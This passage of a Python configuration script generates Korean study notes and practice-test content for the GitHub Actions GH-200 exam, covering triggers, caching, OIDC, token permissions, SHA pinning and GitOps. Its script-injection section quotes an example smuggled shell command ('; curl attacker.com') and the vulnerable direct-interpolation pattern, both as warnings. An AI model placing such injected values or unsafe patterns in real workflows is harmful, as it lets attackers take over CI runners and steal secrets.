                    "diff": "단순 순차 실행보다 그룹별 큐잉(`false`)과 PR 자동 취소(`true`)를 목적에 맞게 분리 적용합니다.",
                },
                {
                    "name": "`workflow_dispatch` vs `repository_dispatch`",
                    "option": "운영자가 UI·CLI에서 입력 파라미터와 함께 특정 워크플로우를 수동 실행할 때는 `workflow_dispatch`, 외부 시스템 웹훅으로 다수 워크플로우를 연계할 때는 `repository_dispatch`를 쓴다",
                    "best_for": "타입이 지정된 수동 운영 실행(`workflow_dispatch`)과 외부 이벤트 기반 다중 워크플로우 팬아웃(`repository_dispatch`) 구분",
                    "constraint": "`workflow_dispatch`는 기본 브랜치(default branch)에 존재해야 UI에 표시됨을 준수",
                    "limit": "`workflow_dispatch`는 지정된 단일 워크플로우만 실행하며, `repository_dispatch`는 GitHub UI 수동 실행 버튼을 제공하지 않음",
                    "diff": "수동 운영 트리거와 외부 REST API 이벤트 버스 트리거의 차이를 정확히 구분합니다.",
                },
                {
                    "name": "Matrix `fail-fast: false` & `include`/`exclude`",
                    "option": "멀티 OS·버전 호환성 매트릭스에서 한 조합 실패 시 나머지 테스트가 강제 취소되지 않도록 `fail-fast: false`를 설정하고 `exclude`/`include`로 예외 조합을 제어한다",
                    "best_for": "Linux/macOS/Windows 및 다중 런타임 버전 중 실패 원인을 전체 매트릭스에서 한 번에 수집",
                    "constraint": "`max-parallel`로 외부 테스트 DB나 라이선스 서버 과부하 방지",
                    "limit": "기본값 `fail-fast: true`는 하나의 매트릭스 Job만 실패해도 진행 중인 모든 타 OS 테스트를 즉시 취소해 디버깅 정보를 잃게 함",
                    "diff": "수동으로 9개 Job을 복붙하는 대신 단일 Matrix 전략과 `fail-fast`/`include`/`exclude`로 유지보수성을 극대화합니다.",
                },
            ]),
        ]),
        ("domain2", "🧩", "D2: 재사용 · 캐싱 · 액션 개발", 25, 500, "Domain 2: 워크플로우 재사용, 캐싱/아티팩트 및 커스텀 액션", [
            ("Reusable Workflow vs Composite Action & Cache vs Artifact", [
                {
                    "name": "Reusable Workflow (`workflow_call`) vs Composite Action vs Starter Workflow",
                    "option": "다중 Job·환경 승인·`secrets: inherit`이 필요한 전사 표준 파이프라인은 Reusable Workflow(`workflow_call`)로, 단일 Job 내 반복 Step 묶음은 Composite Action으로 설계한다",
                    "best_for": "전사 100개 리포지토리의 배포 파이프라인을 중앙에서 버전 관리하며 즉시 일괄 반영",
                    "constraint": "Starter Workflow(최초 복사 후 단절)의 유지보수 파편화 문제 제거",
                    "limit": "Composite Action은 Step 단위라 `secrets:` 직접 선언이나 독립 Environment 승인 게이트를 가질 수 없으며, Starter Workflow는 복사 후 중앙 업데이트가 전파되지 않음",
                    "diff": "Job 수준 재사용(`workflow_call`), Step 수준 재사용(Composite), 1회성 템플릿(Starter)의 경계를 정확히 활용합니다.",
                },
                {
                    "name": "`actions/cache` vs `actions/upload-artifact`",
                    "option": "워크플로우 실행 간 npm/pip/Maven 의존성 재사용에는 `actions/cache`를, 동일 실행 내 Build→Deploy Job 간 바이너리 전달·보관에는 `upload/download-artifact`를 사용한다",
                    "best_for": "빌드 시간 단축(캐시)과 결정론적 빌드 산출물 전달·감사 보관(아티팩트)의 명확한 역할 분리",
                    "constraint": "캐시는 7일 미사용 시 자동 삭제·브랜치 격리되며 아티팩트는 최대 90/400일 보존 설정 가능",
                    "limit": "`actions/cache`는 용량(10GB) 초과나 7일 경과 시 언제든 축출될 수 있으므로 Job 간 필수 빌드 산출물 전달 수단으로 사용하면 파이프라인이 간헐적으로 실패함",
                    "diff": "성능 최적화용 임시 캐시와 파이프라인 계약 산출물(Artifact)을 혼동하지 않고 정확히 분리합니다.",
                },
                {
                    "name": "JavaScript Action vs Docker Container Action",
                    "option": "Linux·macOS·Windows 크로스 플랫폼 고속 실행에는 JavaScript Action을, 특정 OS 바이너리·도구 패키징이 필수인 Linux 전용 작업에는 Docker Container Action을 선택한다",
                    "best_for": "컨테이너 빌드 지연 없는 초고속 크로스 플랫폼 커스텀 액션 실행(JS) vs 완전 격리된 도구 환경 보장(Docker)",
                    "constraint": "macOS/Windows 러너에서 Docker Container Action이 실행 불가한 제약 회피",
                    "limit": "Docker Container Action은 Linux 러너에서만 동작하며 매 실행마다 이미지 빌드/풀 오버헤드가 발생함",
                    "diff": "러너 OS 호환성과 기동 속도 트레이드오프에 맞춰 최적의 액션 런타임을 선택합니다.",
                },
                {
                    "name": "Job `container:` vs `services:` 네트워킹",
                    "option": "Job 자체가 `container:` 내부에서 실행될 때는 동일 Docker 브리지 네트워크의 `services:`(예: postgres)에 `localhost`가 아닌 서비스 레이블명(`postgres:5432`)으로 접속한다",
                    "best_for": "컨테이너화된 통합 테스트 Job에서 DB/Redis 서비스 컨테이너 연결 실패 오류 방지",
                    "constraint": "호스트 러너 직접 실행 시 `localhost:<mapped_port>`, `container:` 실행 시 `<service_label>:<port>` 규칙 준수",
                    "limit": "Job에 `container:`를 지정한 상태에서 `localhost:5432`로 호출하면 서비스 컨테이너가 아닌 Job 컨테이너 자신을 가리켜 Connection Refused가 발생함",
                    "diff": "GitHub Actions 서비스 컨테이너 네트워킹의 대표적 함정을 정확히 구분해 안정적 통합 테스트를 구축합니다.",
                },
            ]),
        ]),
        ("domain3", "🔐", "D3: OIDC · 최소권한 · 공급망 보안", 25, 500, "Domain 3: OIDC 키리스 인증, GITHUB_TOKEN 및 공급망 보안", [
            ("엔터프라이즈 CI/CD 보안 및 공급망 방어", [
                {
                    "name": "OIDC Keyless Cloud Auth (`permissions: id-token: write`)",
                    "option": "워크플로우에 `permissions: id-token: write`를 부여하고 AWS/Azure/GCP IAM 신뢰 정책에서 JWT `sub` 클레임(`repo:org/app:environment:prod`)을 검증해 단기 임시 자격증명을 발급받는다",
                    "best_for": "장기 정적 클라우드 Access Key/Service Principal 시크릿을 GitHub Secrets에서 전면 제거",
                    "constraint": "특정 리포지토리·브랜치·프로덕션 환경에서만 역할 수임(AssumeRole)을 허용하도록 `sub` 조건 정밀 제한",
                    "limit": "정적 클라우드 키를 Secrets에 저장하면 주기적 교체 부담과 유출 시 영구적 침해 위험이 남으며, `sub` 클레임을 와일드카드(`*`)로 열면 타 브랜치에서 Prod 권한을 탈취할 수 있음",
                    "diff": "정적 시크릿 기반 인증 대비 키 교체 제로·최소 수명 토큰·환경 단위 세밀한 인가를 달성합니다.",
                },
                {
                    "name": "`GITHUB_TOKEN` 최소 권한 (`permissions:`) 및 재귀 방지",
                    "option": "워크플로우 최상단에 `permissions: contents: read`를 선언해 나머지 모든 스코프를 자동 `none`으로 잠그고, 필요한 Job에만 최소 쓰기 권한을 부여한다",
                    "best_for": "침해된 서드파티 액션이나 스크립트가 저장소 코드·패키지·릴리스를 무단 변조하는 피해 반경 최소화",
                    "constraint": "`GITHUB_TOKEN`으로 생성한 커밋/태그는 무한 루프 방지를 위해 후속 워크플로우를 자동 트리거하지 않으므로 체이닝 시 GitHub App 토큰 사용",
                    "limit": "조직 기본값을 Read-Write로 방치하면 모든 PR/빌드 Job이 불필요한 쓰기 권한을 갖게 되어 공급망 공격에 취약함",
                    "diff": "단 하나의 키만 `permissions:`에 명시해도 나머지 미지정 권한이 자동으로 `none`이 되는 원리를 활용해 제로 트러스트를 구현합니다.",
                },
                {
                    "name": "40자 Full Commit SHA Pinning + Dependabot 자동 갱신",
                    "option": "서드파티 액션을 가변 태그(`@v4`) 대신 불변 40자 커밋 SHA(`@a1b2c3... # v4.2.0`)로 고정하고 Dependabot(`package-ecosystem: github-actions`)으로 보안 업데이트를 자동화한다",
                    "best_for": "외부 액션 저장소가 탈취되어 기존 `@v4` 태그가 악성 커밋으로 Force-Push되는 공급망 공격 원천 차단",
                    "constraint": "불변성(SHA)과 최신 보안 패치 유지(Dependabot PR)의 균형 달성",
                    "limit": "브랜치(`@main`)나 메이저 태그(`@v4`)는 업스트림 소유자가 언제든 다른 커밋으로 덮어쓸 수 있는 가변 참조임",
                    "diff": "단순 버전 태그 참조 대비 실제 실행되는 코드의 암호학적 무결성을 보장합니다.",
                },
                {
                    "name": "Script Injection 방어 (`env:` 간접 전달)",
                    "option": "`github.event.issue.title` 등 외부 사용자 입력 표현식(`${{ }}`)을 `run:` 셸 명령에 직접 삽입하지 않고 `env:` 변수로 바인딩한 뒤 큰따옴표(`\"$TITLE\"`)로 안전하게 참조한다",
                    "best_for": "이슈 제목·PR 제목·브랜치명에 `; curl attacker.com` 같은 셸 명령을 주입해 러너를 장악하는 Script Injection 원천 차단",
                    "constraint": "표현식이 셸 실행 전에 문자열 치환되는 GitHub Actions 평가 순서 이해",
                    "limit": "`run: echo \"${{ github.event.pull_request.title }}\"`처럼 직접 보간하면 큰따옴표를 닫고 임의 셸 명령을 실행하는 인젝션이 즉시 성공함",
                    "diff": "입력 문자열 정규식 필터링에 의존하는 취약한 방식 대신 OS 환경변수 경계로 코드와 데이터를 완벽히 분리합니다.",
                },
            ]),
        ]),
        ("domain4", "🚀", "D4: 엔터프라이즈 러너 · GitOps CD", 25, 500, "Domain 4: 엔터프라이즈 러너 관리, 환경 통제 및 Pull 기반 GitOps", [
            ("엔터프라이즈 러너, 환경 거버넌스 및 Pull 기반 GitOps", [
                {
                    "name": "Ephemeral Self-Hosted Runners (ARC on K8s) vs Persistent Runners",
                    "option": "폐쇄망·특수 GPU 워크로드용 셀프 호스티드 러너는 Kubernetes Actions Runner Controller(ARC) 기반 Ephemeral(일회성) 모드로 운영하고 퍼블릭 리포지토리에는 연결하지 않는다",
                    "best_for": "Job 종료 즉시 컨테이너·디스크·자격증명을 완전 파기해 이전 Job 잔여물에 의한 교차 오염(Cross-Job Contamination) 방지",
                    "constraint": "Runner Groups 정책으로 허용된 프라이빗 리포지토리와 워크플로우만 접근 통제",
                    "limit": "영구(Persistent) 셀프 호스티드 러너는 이전 빌드의 임시 파일·캐시·권한이 그대로 남아 보안 사고와 빌드 비일관성을 유발함",
                    "diff": "고정 VM 영구 러너 대비 보안 격리성과 트래픽 기반 오토스케일링(0→N) 비용 효율이 압도적입니다.",
                },
                {
                    "name": "Environment Protection Rules & Secrets 우선순위",
                    "option": "프로덕션 배포 Job에 `environment: production`을 지정하고 필수 승인자(Required Reviewers)·배포 브랜치 제한(`main` only)을 통과한 뒤에만 Environment Secrets가 복호화되게 통제한다",
                    "best_for": "개발자가 임의 피처 브랜치에서 프로덕션 배포 시크릿에 접근하거나 승인 없이 배포하는 사고 원천 차단",
                    "constraint": "시크릿 우선순위(Environment > Repository > Organization)를 활용한 환경별 안전 오버라이드",
                    "limit": "Repository 수준에 프로덕션 시크릿을 두면 보호 규칙 없이 어떤 브랜치의 워크플로우에서도 접근 가능해짐",
                    "diff": "단순 브랜치 보호 규칙만으로는 막지 못하는 배포 시점 승인 게이트와 시크릿 접근 경계를 결합합니다.",
                },
                {
                    "name": "Pull-Based GitOps (GitHub Actions CI + Argo CD / Flux CD)",
                    "option": "GitHub Actions(CI)는 이미지 빌드·Cosign 서명 후 GitOps 매니페스트 리포지토리만 갱신하고, 클러스터 내부 Argo CD/Flux(CD)가 Git을 Pull해 자동 동기화·드리프트 복구한다",
                    "best_for": "외부 CI 러너에 클러스터 관리자(`kubeconfig`) 권한을 부여하지 않으면서 지속적 드리프트 자가 치유(Self-Healing) 달성",
                    "constraint": "CI(빌드·서명)와 CD(클러스터 조정)의 보안 경계 분리 및 Git 커밋 기반 100% 감사 추적성",
                    "limit": "Push 방식 CI(`kubectl apply`)는 CI 러너에 높은 클러스터 권한이 필요하며 배포 후 수동 변경(Drift)을 감지·복구하지 못함",
                    "diff": "기존 Push 기반 CI/CD 파이프라인 대비 보안·감사·멀티 클러스터 일관성에서 엔터프라이즈 표준입니다.",
                },
                {
                    "name": "CodeQL (SAST) vs Dependabot (SCA Alerts / Security / Version Updates)",
                    "option": "자체 작성 소스코드의 보안 취약점은 CodeQL(SAST)로 분석하고, 오픈소스 패키지·GitHub Actions SHA 취약점 및 최신화는 Dependabot Security/Version Updates로 자동 PR 관리한다",
                    "best_for": "1st-party 코드 결함(SQLi, XSS)과 3rd-party 의존성 CVE를 빈틈없이 자동 방어하는 DevSecOps 체계",
                    "constraint": "PR 머지 전 Code Scanning 필수 체크로 신규 취약점 유입 차단",
                    "limit": "Dependabot은 오픈소스 의존성 버전 CVE만 탐지할 뿐 직접 작성한 비즈니스 로직의 인젝션 취약점(CodeQL 영역)은 찾지 못함",
                    "diff": "SAST(CodeQL)와 SCA(Dependabot)의 상호 보완적 역할을 결합해 엔드투엔드 코드 보안을 완성합니다.",
                },
            ]),
        ]),
    ],
    "overview_md": """# GitHub Actions (GH-200) & Enterprise GitOps 종합 학습 가이드

> **Microsoft Learn 공식 `GH-200` 시험 출제 기준**과 엔터프라이즈 **DevSecOps · Pull 기반 GitOps(Argo CD / Flux)** 실무 아키텍처를 통합한 교재 및 **2,000문항 고난도 CBT**입니다.

![GitHub Actions CI Architecture](images/01_gha_workflow_architecture.svg)

## 1. 시험 개요 (`GH-200`)

| 항목 | 세부 내용 |
| :--- | :--- |
| **시험 코드 / 주관** | `GH-200` (GitHub Actions · Microsoft Learn / Pearson VUE) |
| **문항 / 시간 / 합격** | 약 60~65문항 · 100분 · 700/1000점 (70%) |
| **핵심 출제 포인트** | `pull_request` vs `pull_request_target`, Reusable vs Composite, OIDC `id-token: write`, 40자 SHA Pinning, Ephemeral ARC Runners, GitOps 분리 |

## 2. 4대 핵심 영역 학습 로드맵

1. **D1: 워크플로우 · 트리거 · 매트릭스 (25%)** — `pull_request_target` 방어, `concurrency`, `workflow_dispatch` vs `repository_dispatch`, `fail-fast`
2. **D2: 재사용 · 캐싱 · 커스텀 액션 (25%)** — Reusable Workflow vs Composite vs Starter, Cache vs Artifact, JS vs Docker Action, `services:` 네트워킹
3. **D3: OIDC · 최소권한 · 공급망 보안 (25%)** — OIDC `sub` 클레임, `GITHUB_TOKEN` `permissions:`, 40자 SHA Pinning, `env:` 인젝션 방어
4. **D4: 엔터프라이즈 러너 & GitOps CD (25%)** — Ephemeral ARC 러너, Environment Protection Rules, Pull 기반 Argo CD/Flux, CodeQL vs Dependabot
""",
    "domain_mds": {
        "domain1": """# Domain 1: 워크플로우 작성, 트리거, 매트릭스 및 동시성 (25%)

## 실전 최다 함정 비교

| 비교 항목 | 안전/권장 패턴 | 위험/주의 함정 |
| :--- | :--- | :--- |
| **포크 PR 트리거** | `pull_request` (읽기 전용 토큰, 시크릿 비노출) | `pull_request_target` + PR 코드 체크아웃 (**Pwn Request** RCE) |
| **동시성 제어** | PR CI: `cancel-in-progress: true` / Prod 배포: `false` | Terraform Apply에 `true` 설정 시 State 손상 |
| **매트릭스 전략** | `fail-fast: false`로 모든 OS 실패 원인 수집 | 기본값 `true`는 1개 실패 시 나머지 Job 즉시 취소 |
""",
        "domain2": """# Domain 2: 워크플로우 재사용, 캐싱 및 커스텀 액션 (25%)

| 구분 | 호출 단위 | 러너/컨텍스트 | `secrets:` 직접 선언 | 최적 용도 |
| :--- | :---: | :---: | :---: | :--- |
| **Reusable Workflow** | Job (`jobs.<id>.uses`) | 독립 러너 VM | 가능 (`secrets: inherit`) | 전사 표준 배포 파이프라인 |
| **Composite Action** | Step (`steps[].uses`) | 호출 Job 러너 공유 | 불가 (`inputs` 전달) | 반복 셸·액션 스텝 묶음 |
| **Starter Workflow** | `.github` 템플릿 복사 | 복사 후 독립 파일 | 해당 없음 | 신규 리포 초기 스캐폴딩 |

- **`actions/cache`** 는 실행 간 의존성 속도 최적화용(7일 미사용 시 축출 가능), **`upload-artifact`** 는 동일 실행 Job 간 산출물 전달 및 다운로드 보관용입니다.
""",
        "domain3": """# Domain 3: OIDC 키리스 인증 및 공급망 보안 (25%)

1. **OIDC 키리스 인증**: `permissions: id-token: write` → GitHub JWT 발급 → 클라우드 IAM에서 `sub` 클레임(`repo:org/repo:environment:prod`) 검증 후 단기 토큰 발급.
2. **`GITHUB_TOKEN` 최소 권한**: `permissions:`에 하나라도 명시하면 나머지 미지정 스코프는 **자동 `none`** 으로 잠깁니다.
3. **40자 Commit SHA 핀닝**: `@v4` 같은 가변 태그 대신 `@<40-char-sha>`로 고정하고 Dependabot으로 자동 갱신 PR을 받습니다.
4. **Script Injection 방어**: `run:` 내부에 `${{ github.event.* }}`를 직접 쓰지 말고 반드시 `env:`를 경유해 `"$VAR"`로 참조합니다.
""",
        "domain4": """# Domain 4: 엔터프라이즈 러너 및 Pull 기반 GitOps (25%)

![GitHub Actions + GitOps](images/02_gha_gitops_pull.svg)

- **Ephemeral Self-Hosted Runner (ARC)**: 매 Job마다 깨끗한 K8s Pod로 기동 후 즉시 파기해 교차 오염을 차단합니다. 퍼블릭 리포지토리에는 셀프 호스티드 러너를 절대 연결하지 않습니다.
- **Pull-Based GitOps**: GitHub Actions(CI)는 이미지 빌드·서명과 선언적 매니페스트 커밋까지만 담당하고, 클러스터 내부 **Argo CD / Flux** 가 Pull 방식으로 동기화 및 드리프트 자동 복구를 수행합니다.
""",
    },
    "glossary_md": """# 📖 GitHub Actions (GH-200) & GitOps 대백과 용어사전

### `pull_request_target` (Pwn Request 위험)
베이스 브랜치 컨텍스트로 쓰기 권한 `GITHUB_TOKEN`과 시크릿을 가진 채 실행되는 트리거. 외부 포크 PR 코드를 체크아웃해 실행하면 치명적 시크릿 탈취 사고가 발생합니다.

### Reusable Workflow (`workflow_call`)
Job 단위(`jobs.<id>.uses`)로 호출되는 중앙 관리형 재사용 워크플로우. 독립 러너, 다중 Job, `secrets: inherit`, Environment 승인 게이트를 지원합니다.

### OIDC (`id-token: write`)
정적 클라우드 시크릿 없이 GitHub OIDC 공급자가 발급한 단기 JWT의 `sub` 클레임을 검증해 AWS/Azure/GCP 임시 자격증명을 발급받는 키리스 인증 표준입니다.

### 40-Character Commit SHA Pinning
가변 버전 태그(`@v4`)가 공급망 공격으로 변조되는 위험을 막기 위해 서드파티 액션을 불변 40자 커밋 해시로 고정하는 보안 모범 사례입니다.

### Ephemeral Runner / ARC (Actions Runner Controller)
단일 Job 실행 직후 스스로 삭제되는 일회성 셀프 호스티드 러너로, Kubernetes ARC를 통해 자동 확장과 교차 오염 차단을 동시에 달성합니다.

### Pull-Based GitOps (Argo CD / Flux)
외부 CI에 클러스터 관리자 키를 주지 않고, 클러스터 내부 컨트롤러가 Git 선언 상태를 지속 감시(Pull)해 배포 및 드리프트 자가 치유를 수행하는 운영 패턴입니다.
""",
}


def main():
    build_complete_track(TERRAFORM_CFG)
    build_complete_track(GHA_CFG)


if __name__ == "__main__":
    main()
